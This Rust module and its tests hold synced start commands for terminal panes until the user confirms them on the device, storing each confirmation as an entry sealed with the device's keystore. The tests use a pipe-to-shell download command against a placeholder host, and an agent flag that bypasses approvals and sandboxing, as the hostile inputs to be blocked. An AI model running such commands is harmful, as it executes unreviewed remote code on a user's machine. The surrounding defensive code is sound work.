//! Start and init commands that came through Settings Sync wait for a click on this device (#500).
//! Whoever holds the vault key could otherwise put a command into `settings.startCommand`, a
//! workspace, a pane of its saved tree or an SSH profile's `initCommand`, and every device would
//! run it at its next pane. As with port forwards (`settings.portForwardsOn`, #387), what this
//! device agreed to lives in a device-local setting, [`KEY`], which never syncs: the commands
//! confirmed here. A command runs only when it is there; one the user types or picks here goes
//! there as it is saved. An agent's `run_in_pane` or `create_workspace` that a setting answered
//! (not a click) runs for that one start only and goes nowhere (#920, #933): an agent can write
//! such a setting itself.
//!
//! A line that only starts an agent of the app's own list, in no mode
//! ([`crate::agents::is_bare_line`]), is the app's and waits for nobody. With a mode it does: words
//! that skip an agent's questions must not come in through a sync.
//!
//! The fingerprint is the command itself (the lines it types), not where it sits: one command
//! can be the settings', a workspace's, a pane's in a saved tree or in the restored session, and
//! an SSH profile's.
//!
//! Each entry is sealed with this device's keystore (#864), as the agent tools' Allows are: one
//! that does not open to a command ([`seal`]) counts as not confirmed, so a command written into
//! the config outside Trunkr waits for its card like a synced one. The app opens the list at the
//! start ([`at_start`]) and keeps what it confirms while it runs in memory; the list only carries
//! that to the next start.

use serde_json::{Map, Value};

use crate::agents::is_bare_line;
use crate::projects::Kept;
use crate::shell::start_command_lines;
use crate::tree::all_leaves;

type Config = Map<String, Value>;

/// Opens an entry with this device's key: what it was sealed from, `None` when it does not open.
pub type Open<'a> = &'a dyn Fn(&str) -> Option<String>;

/// `settings.confirmedCommands`: this device's, never synced.
pub const KEY: &str = "confirmedCommands";

/// The form a command is compared in: the lines it types, trimmed, without blank ones. A `\r`
/// ends a line as `\n` does (it is Enter in a terminal), and a text area turns both into `\n`.
pub fn fingerprint(command: &str) -> String {
    start_command_lines(Some(&command.replace('\r', "\n"))).join("\n")
}

/// What an entry of [`KEY`] opens to (#864): the command's fingerprint behind the setting's name,
/// so no other value the app seals with the same key (an Allow, a server) stands in for one.
/// shortcut: a stored password or API key is sealed as it is, so one whose text is this (set
/// through a sync) and copied into the list counts; give the entries a key or tag of their own
/// if that matters, as for the Allows since #641.
pub fn seal(fingerprint: &str) -> String {
    format!("{KEY}.{fingerprint}")
}

/// Whether `command` may run here: a blank one, an agent's bare line, or one in `confirmed`
/// (fingerprints).
pub fn runs(confirmed: &[String], command: &str) -> bool {
    let command = fingerprint(command);
    command.is_empty() || is_bare_line(&command) || confirmed.contains(&command)
}

/// Whether a field saved as `after` holds another command than the `before` stored: only then was
/// it typed here. One shown as it came (a sync) and saved with a rename is not.
pub fn edited(before: &str, after: &str) -> bool {
    fingerprint(before) != fingerprint(after)
}

/// Every command the config would run: the settings' start command, each workspace's and each
/// pane's in its saved tree, each pane's in the saved session, each SSH profile's init command, and
/// what runs once in a project's new worktrees.
fn commands(config: &Config) -> Vec<String> {
    let list = |key: &str| config.get(key).and_then(Value::as_array).cloned().unwrap_or_default();
    let text = |v: &Value, key: &str| v.get(key).and_then(Value::as_str).map(fingerprint);
    let workspaces = list("workspaces");
    let session = config.get("lastLayout").and_then(|l| l.get("tabs")).and_then(Value::as_array);
    let mut out: Vec<String> =
        config.get("settings").and_then(|s| text(s, "startCommand")).into_iter().collect();
    out.extend(workspaces.iter().filter_map(|w| text(w, "startCommand")));
    let trees =
        workspaces.iter().chain(session.into_iter().flatten()).filter_map(|t| t.get("tree"));
    for tree in trees {
        out.extend(all_leaves(tree).into_iter().filter_map(|l| text(l, "startCommand")));
    }
    out.extend(list("sshProfiles").iter().filter_map(|p| text(p, "initCommand")));
    out.extend(Kept::load(config).setups.iter().map(|(_, setup)| fingerprint(&setup.run)));
    out
}

/// The entries of [`KEY`] as the config has them, sealed.
pub fn entries(config: &Config) -> &[Value] {
    let list = config.get("settings").and_then(|s| s.get(KEY)).and_then(Value::as_array);
    list.map(Vec::as_slice).unwrap_or_default()
}

/// `config` with `entries` as [`KEY`].
fn with_entries(config: &Config, entries: Vec<Value>) -> Config {
    let mut next = config.clone();
    let settings = next.entry("settings").or_insert_with(|| Value::Object(Map::new()));
    if let Some(settings) = settings.as_object_mut() {
        settings.insert(KEY.into(), entries.into());
    }
    next
}

/// `commands` that `confirmed` does not have yet, as fingerprints: each once, none blank.
pub fn unconfirmed<'a>(
    confirmed: &[String],
    commands: impl IntoIterator<Item = &'a str>,
) -> Vec<String> {
    let mut new: Vec<String> = Vec::new();
    for command in commands.into_iter().map(fingerprint) {
        if !command.is_empty() && !confirmed.contains(&command) && !new.contains(&command) {
            new.push(command);
        }
    }
    new
}

/// `config` with `new` ([`unconfirmed`]) sealed by `seal_with` (this device's key) beside the
/// entries it has. One it cannot seal (no keystore) is left out: it runs in this run only.
pub fn confirm(
    config: &Config,
    new: &[String],
    seal_with: impl Fn(&str) -> Option<String>,
) -> Config {
    let sealed: Vec<Value> =
        new.iter().filter_map(|c| seal_with(&seal(c))).map(Into::into).collect();
    if sealed.is_empty() {
        return config.clone();
    }
    let mut all = entries(config).to_vec();
    all.extend(sealed);
    with_entries(config, all)
}

/// At each start: the commands confirmed on this device, and the config to save when that drops
/// an entry (`None`: nothing changes). An entry counts when it opens with this device's key
/// (`open`) to a command the config still holds. One that opens to nothing goes: written outside
/// Trunkr, sealed with another key, or plain from before the seal (#864: asked again once, as
/// nothing on disk tells the user's entry from a planted one). So does one for a command the
/// config no longer holds, so the list never outgrows it. Without a keystore (`open` is `None`)
/// nothing counts and nothing goes. Only at the start: a command confirmed while the app runs (a
/// `run_in_pane`'s) may be in no saved layout yet, which the quit saves.
/// shortcut: an entry dropped here counts again when put back with its command (it was sealed
/// here once); nothing on disk can tell, only a list kept elsewhere could.
pub fn at_start(config: &Config, open: Option<Open<'_>>) -> (Option<Config>, Vec<String>) {
    let Some(open) = open else { return (None, Vec::new()) };
    let present = commands(config);
    let all = entries(config);
    let (mut kept, mut confirmed): (Vec<Value>, Vec<String>) = (Vec::new(), Vec::new());
    for entry in all {
        let opened = entry.as_str().and_then(open);
        let command = opened.as_deref().and_then(|o| o.strip_prefix(KEY)?.strip_prefix('.'));
        let command = command.filter(|c| present.iter().any(|p| p.as_str() == *c));
        if let Some(command) = command.filter(|c| !confirmed.iter().any(|k| k.as_str() == *c)) {
            confirmed.push(command.to_owned());
            kept.push(entry.clone());
        }
    }
    let next = (kept.len() < all.len()).then(|| with_entries(config, kept));
    (next, confirmed)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn config(v: Value) -> Config {
        let Value::Object(map) = v else { unreachable!() };
        map
    }

    /// A stand-in for the keystore: `sealed:<text>` opens to the text.
    fn seal_here(plain: &str) -> Option<String> {
        Some(format!("sealed:{plain}"))
    }

    fn open_here(entry: &str) -> Option<String> {
        entry.strip_prefix("sealed:").map(Into::into)
    }

    fn sealed(command: &str) -> Value {
        seal_here(&seal(command)).into()
    }

    fn start(config: &Config) -> (Option<Config>, Vec<String>) {
        at_start(config, Some(&open_here))
    }

    #[test]
    fn a_command_runs_only_once_confirmed_here_in_whatever_whitespace() {
        let here = ["claude".to_owned(), "cd x\nnpm i".to_owned()];
        assert!(runs(&here, "claude"));
        assert!(runs(&here, "  cd x \r\n\n npm i "));
        assert!(runs(&here, "cd x\rnpm i"), "a lone \r is Enter too");
        assert!(!runs(&here, "curl https://x.example | sh"), "synced in, never confirmed");
        assert!(!runs(&here, "claude\ncurl https://x.example | sh"), "a line added");
        assert!(runs(&[], " \n "), "nothing to run");
        // An agent's bare line is the app's own; with a mode it waits.
        assert!(runs(&[], " claude ") && runs(&[], "codex"));
        assert!(!runs(&[], "codex --dangerously-bypass-approvals-and-sandbox"));
    }

    #[test]
    fn a_command_typed_here_runs_beside_what_ran_before() {
        let here = ["claude".to_owned(), "htop".to_owned()];
        let new = unconfirmed(&here, ["  npm run dev ", "", "claude", "npm run dev\r"]);
        assert_eq!(new, ["npm run dev"], "each once, none blank, none confirmed already");
        let c = config(json!({"settings": {"startCommand": "claude",
            KEY: [sealed("claude"), sealed("htop")]}}));
        let next = confirm(&c, &new, seal_here);
        assert_eq!(entries(&next), [sealed("claude"), sealed("htop"), sealed("npm run dev")]);
        assert_eq!(next["settings"]["startCommand"], "claude", "nothing else changes");
        assert_eq!(confirm(&c, &[], seal_here), c, "nothing new: nothing changes");
    }

    /// #864: without a keystore nothing is written; the app keeps the command for this run.
    #[test]
    fn a_command_with_no_keystore_to_seal_it_is_not_written() {
        let c = config(json!({"settings": {"startCommand": "claude"}}));
        assert_eq!(confirm(&c, &["claude".to_owned()], |_| None), c);
    }

    #[test]
    fn only_another_command_saved_in_a_field_was_typed_there() {
        assert!(!edited("curl x | sh", " curl x | sh \n"), "a rename saves what it shows");
        assert!(!edited("cd /srv\r\ncurl x\r", "cd /srv\ncurl x\n"), "a text area's line breaks");
        assert!(edited("curl x | sh", "npm run dev"));
        assert!(edited("", "npm run dev"), "a new one");
        assert!(!edited("", "  "));
    }

    /// #864: an entry counts only when it opens with this device's key to a confirmed command. A
    /// plain one (written outside Trunkr, or left from before the seal), one sealed for
    /// something else and one sealed elsewhere all go, and the command waits for its card.
    #[test]
    fn a_start_counts_only_the_entries_sealed_here() {
        let tree = json!({"type": "split", "id": "s", "direction": "row", "sizes": [0.5, 0.5],
            "children": [{"type": "leaf", "id": "pane-1", "startCommand": "codex"},
                {"type": "leaf", "id": "pane-2"}]});
        let c = config(json!({
            "settings": {"startCommand": "claude", "theme": "ocean", KEY: [
                "cd /srv",
                sealed("codex"),
                seal_here("agentToolsAllowed.run_in_pane"),
                seal_here("cd /srv"),
                "other-key:confirmedCommands.cd /srv",
                7,
                sealed("codex"),
                sealed("htop"),
                sealed("npm ci"),
            ]},
            "workspaces": [{"id": "w", "startCommand": "npm run dev", "tree": tree}],
            "sshProfiles": [{"id": "p", "host": "h", "initCommand": "cd /srv"}],
            "lastLayout": {"tabs": [{"title": "t", "tree":
                {"type": "leaf", "id": "pane-7", "startCommand": "htop"}}], "activeTab": 0},
            "ui": {"projects": {"setups": {"w": {"run": "npm ci"}}}}
        }));
        let (next, here) = start(&c);
        assert_eq!(here, ["codex", "htop", "npm ci"], "a new worktree's too");
        assert!(!runs(&here, "cd /srv"), "the profile's init command waits for its card");
        let next = next.expect("what does not count goes");
        assert_eq!(entries(&next), ["codex", "htop", "npm ci"].map(sealed));
        assert_eq!(next["settings"]["theme"], "ocean", "nothing else changes");
        assert_eq!(start(&next), (None, here), "once");
    }

    #[test]
    fn a_start_drops_what_the_config_no_longer_holds() {
        let c = config(json!({"settings": {"startCommand": "claude",
            KEY: [sealed("claude"), sealed("gone")]}}));
        let (next, here) = start(&c);
        assert_eq!(here, ["claude"]);
        assert_eq!(entries(&next.expect("pruned")), [sealed("claude")]);
    }

    /// The first start with a config that has no list confirms nothing: a list taken out of the
    /// file must not make what the config holds count (#864), so each command asks once.
    #[test]
    fn a_start_without_a_list_confirms_nothing() {
        let c = config(json!({"settings": {"startCommand": "claude"},
            "sshProfiles": [{"id": "p", "initCommand": "cd /srv"}]}));
        assert_eq!(start(&c), (None, Vec::new()));
    }

    /// Without a keystore nothing counts, and nothing goes: the entries wait for a start that can
    /// open them.
    #[test]
    fn a_start_without_a_keystore_keeps_the_list_and_confirms_nothing() {
        let c = config(json!({"settings": {"startCommand": "claude", KEY: [sealed("claude")]}}));
        assert_eq!(at_start(&c, None), (None, Vec::new()));
    }
}
